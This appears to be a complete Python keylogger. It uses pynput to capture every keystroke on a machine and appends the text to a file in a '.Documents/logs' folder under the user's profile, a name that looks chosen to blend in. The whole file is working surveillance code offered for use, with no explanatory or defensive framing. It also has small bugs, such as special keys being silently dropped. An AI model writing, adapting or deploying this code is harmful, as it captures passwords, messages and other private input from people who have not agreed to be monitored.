import os
import sys
from pynput import keyboard
import time


log = []
save_interval = 5

def on_press(key):
    try:
        if hasattr(key,'char') and key.char is not None:
            log.append(key.char)
        elif key == keyboard.Key.backspace:
            if log and len(log) > 0:
                    log.pop()
        elif key == keyboard.Key.enter:
            log.append("\n")
        elif key == keyboard.Key.space:
            log.append(" ")
        elif key == keyboard.Key.tab:
            log.append("\t")
        elif key == keyboard.Key.esc:
            sys.exit()
        else:
            key_str = f"[{key.char}]" if hasattr(key, 'name') else f"[{key}]"
            log.append(key_str)
    except Exception:
        pass

def save_data():
    user_profile = os.environ.get("USERPROFILE",".")

    directory = os.path.join(user_profile,".Documents","logs")
    filename = "keys.txt"
    os.makedirs(directory,exist_ok=True)
    filepath = os.path.join(directory, filename)

    content = "".join(log)

    if content:
        with open(filepath, "a") as f:
            f.write(content)
        log.clear()


def main():
    with keyboard.Listener(on_press=on_press) as listener:
        while listener.running:
            if len(log) > 5:
                save_data()

if __name__ == "__main__":
    main()
